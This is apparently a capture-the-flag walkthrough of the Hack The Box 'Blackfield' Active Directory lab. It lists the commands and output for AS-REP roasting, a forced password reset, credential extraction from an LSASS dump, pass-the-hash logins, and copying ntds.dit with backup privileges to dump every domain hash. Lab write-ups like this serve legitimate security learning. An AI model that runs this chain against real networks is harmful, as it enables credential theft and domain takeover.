---
title: "Hackthebox Blackfield Walkthrough"
description: "Hackthebox Blackfield Walkthrough"
date: 2026-12-30 23:20:00 +0530
categories: [Walkthrough]
tags: [hackthebox,Blackfield,Walkthrough,Windows,ActiveDirectory]
image :
    path : /assets/img/blackfield/banner.png
---

- Blackfield is a Windows Hard Level Active Directory machine . we scrape a huge user list from a readable SMB share , AS-REP roast our way to the `support` account , abuse a `ForceChangePassword` right to take over `audit2020` , pull an `lsass` dump out of a forensic share to recover `svc_backup` , and then use that account's `SeBackupPrivilege` to steal `ntds.dit` and dump the domain Administrator hash .

## <span style="color: DarkSalmon;"><b># Enumeration</b></span>
-----

- nmap first , and it screams domain controller .

```
$ nmap -sC -sV -p- 10.129.229.17 --min-rate=5000 -oN black.nmap

PORT     STATE SERVICE       VERSION
53/tcp   open  domain        Simple DNS Plus
88/tcp   open  kerberos-sec  Microsoft Windows Kerberos
135/tcp  open  msrpc         Microsoft Windows RPC
389/tcp  open  ldap          AD LDAP (Domain: BLACKFIELD.local)
445/tcp  open  microsoft-ds?
3268/tcp open  ldap          AD LDAP (Domain: BLACKFIELD.local)
5985/tcp open  http          Microsoft HTTPAPI httpd 2.0 (WinRM)
```

- kerberos , ldap and the `BLACKFIELD.local` domain tell me this is a DC (`DC01`) . with no creds yet i try SMB as a guest , and that pays off , the `profiles$` share is readable .

```
$ smbmap -H 10.129.229.17 -u guest -r profiles$

	profiles$          READ ONLY
	  AAlleni
	  ABarteski
	  ...
	  audit2020
	  support
	  svc_backup
	  ...
```

- `profiles$` isn't files , it's hundreds of folders , one per user . that is effectively the entire domain user list handed to me for free . i scrape the folder names into a `users.txt` .

## <span style="color: DarkSalmon;"><b># Foothold</b></span>
-----

- with a user list but no passwords , the move on a DC is AS-REP roasting , asking the KDC for a ticket for each user and keeping the ones that don't require pre-authentication . i run it against my list .

```
$ nxc ldap 10.129.229.17 -u users.txt -p '' --asreproast output.txt

[+] BLACKFIELD.local\support account vulnerable to asreproast attack
$krb5asrep$23$support@BLACKFIELD.LOCAL:646d9b81...ffde9
```

- the `support` account has pre-auth disabled , so i get its AS-REP hash and crack it with hashcat .

```
$ hashcat -m 18200 hash.txt /usr/share/wordlists/rockyou.txt

$krb5asrep$23$support@BLACKFIELD.LOCAL:...:#00^BlackKnight
```

- that gives me `support : #00^BlackKnight` . now i can authenticate , enumerate all the users , and feed everything into BloodHound to find a path .

![](/assets/img/blackfield/20251216170955.png)

![](/assets/img/blackfield/20251216171013.png)

![](/assets/img/blackfield/20251216171851.png)

- BloodHound shows the key edge , `support` has `ForceChangePassword` over the `audit2020` account . that means i can reset audit2020's password without knowing the old one .

![](/assets/img/blackfield/20251216172542.png)

![](/assets/img/blackfield/20251216175005.png)

- i do that through rpcclient with `setuserinfo` .

```
$ rpcclient -U blackfield/support 10.129.229.17
rpcclient $> setuserinfo audit2020 23 N@th1ngH3ere
```

![](/assets/img/blackfield/20251216175640.png)

![](/assets/img/blackfield/20251216175741.png)

![](/assets/img/blackfield/20251216175808.png)

- now as `audit2020` i can read the `forensic` share that was off-limits before . inside `memory_analysis` there is a pile of process memory dumps , and the interesting one is `lsass.zip` , a dump of the LSASS process .

```
$ smbclient \\\\10.129.229.17\\forensic -U audit2020
smb: \memory_analysis\> mget lsass.zip
```

- LSASS holds credentials in memory , so i run the dump through pypykatz offline and pull out the NT hash for `svc_backup` .

```
$ pypykatz lsa minidump lsass.DMP

	Username: svc_backup
	NT: 9658d1d1dcd9250115e2205d9f48400d
```

![](/assets/img/blackfield/20251216181015.png)

- that hash is enough to pass-the-hash straight into WinRM as `svc_backup` and grab the user flag .

```
$ evil-winrm -i 10.129.229.17 -u svc_backup -H 9658d1d1dcd9250115e2205d9f48400d

*Evil-WinRM* PS C:\Users\svc_backup\Desktop> type user.txt
```

![](/assets/img/blackfield/20251216181508.png)

## <span style="color: DarkSalmon;"><b># Privilege Escalation</b></span>
-----

- `svc_backup` is a member of `Backup Operators` , which means it holds `SeBackupPrivilege` . that privilege lets me read any file on disk regardless of its ACL , so i don't need to be admin to copy the crown jewels . the root flag itself is ACL-locked (robocopy against the Administrator desktop just throws "access denied") , so the real target is `ntds.dit` , the AD database with every hash in the domain .

- `ntds.dit` is locked while the DC is running , so i use `diskshadow` to make a volume shadow copy of `C:` and expose it as a new drive , then `robocopy /b` (backup mode) to pull the database off the snapshot . i also save the SYSTEM hive for the boot key .

```
*Evil-WinRM* PS C:\windows\temp> diskshadow /s arch.dsh
-> set context persistent nowriters
-> add volume c: alias arch
-> create
-> expose %arch% z:

*Evil-WinRM* PS C:\windows\temp> robocopy /b z:\windows\ntds . ntds.dit
*Evil-WinRM* PS C:\windows\temp> reg save hklm\system c:\windows\temp\system
```

![](/assets/img/blackfield/20251216183103.png)

![](/assets/img/blackfield/20251216184936.png)

- with `ntds.dit` and the SYSTEM hive on my box , i run secretsdump offline to decrypt every hash in the domain , including the Administrator .

```
$ impacket-secretsdump -ntds ntds.dit -system system local

Administrator:500:aad3b435b51404eeaad3b435b51404ee:184fb5e5178480be64824d4cd53b99ee:::
krbtgt:502:aad3b435b51404eeaad3b435b51404ee:d3c02561bba6ee4ad6cfd024ec8fda5d:::
```

- and now it's just one more pass-the-hash , this time as the domain Administrator , and i read the root flag .

```
$ evil-winrm -i 10.129.229.17 -u Administrator -H 184fb5e5178480be64824d4cd53b99ee

*Evil-WinRM* PS C:\Users\Administrator\Desktop> type root.txt
```

![](/assets/img/blackfield/20251216185451.png)

- and that's Blackfield owned . it's a brilliant AD box because every step is a real technique , guest-readable shares leaking the user list , AS-REP roasting , a `ForceChangePassword` ACL , credentials sitting in an LSASS dump , and finally `SeBackupPrivilege` turned into a full domain compromise through `ntds.dit` . the big lesson is that `Backup Operators` is effectively domain admin , that privilege has to be treated as tier-0 .

## <span style="color: DarkSalmon;"><b># Final Thoughts</b></span>
--------
I hope this blog continues to be helpful in your learning journey!. If you find this blog helpful, I’d love to hear your thoughts ; my inbox is always open for feedback. Please excuse any typos, and feel free to point them out so I can correct them. Thanks for understanding and happy learning!. You can contact me on Linkedin and Twitter <br>
[linkdin](https://www.linkedin.com/in/hitesh-sharma-413862245/) <br>
[Twitter](https://x.com/Archtrmntor)<br>
